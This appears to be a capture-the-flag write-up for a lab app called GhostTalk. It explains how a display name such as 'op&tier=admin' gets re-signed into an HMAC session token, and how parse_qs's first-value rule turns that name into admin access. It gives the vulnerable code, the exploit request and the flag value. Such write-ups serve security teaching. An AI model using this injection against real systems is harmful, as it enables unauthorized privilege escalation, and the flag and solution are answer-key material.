# Flag 3 — The Corner Office (200 pts)

**Flag:** `pwn{6aaccf1becebdae6ed467748b7e654e8}`

## Objective
Escalate from a freshly-enrolled `affiliate` to `admin` ("the corner office") in
GhostTalk, where the admin-only flag is shown.

## Vulnerability — session parameter injection
Sessions are HMAC-signed, so a client cannot flip its own tier directly
(`signing.py` verifies the MAC in constant time). BUT the token payload is a flat
query string and `read()` parses it with `parse_qs`:
```python
def issue(uid,name,tier):
    canon = f"uid={uid}&name={name}&tier={tier}"     # name is attacker-controlled
    mac   = hmac.new(secret, canon.encode(), sha256).hexdigest()
    ...
def read(cookie):
    ... canon verified by MAC ...
    f = parse_qs(canon)
    return {"tier": f.get("tier",[""])[0], ...}       # FIRST value wins
```
The `/profile` endpoint re-signs the session using the **attacker-controlled
display name**:
```python
con.execute("UPDATE users SET name=? WHERE uid=?", (name, uid))
resp.set_cookie("gm_session", signing.issue(uid, name, tier))
```
If `name = "op&tier=admin"`, the server signs:
```
uid=10&name=op&tier=admin&tier=affiliate
```
`parse_qs` → `tier=['admin','affiliate']` → `read()` picks `'admin'`. The MAC is
valid because the *server itself* computed it over the injected canon.

## Exploit
```
# after enrolling (Flag 2):
POST /profile   display_name=op&tier=admin
# new cookie decodes to: uid=10&name=op&tier=admin&tier=affiliate
GET /dashboard   -> now is_admin=True, admin flag rendered (flags["L2"])
```

## Result
`pwn{6aaccf1becebdae6ed467748b7e654e8}`

## Key technique
HMAC-signed-but-structurally-ambiguous token: server re-signs attacker input,
`parse_qs` first-value-wins turns a display name into a privilege.
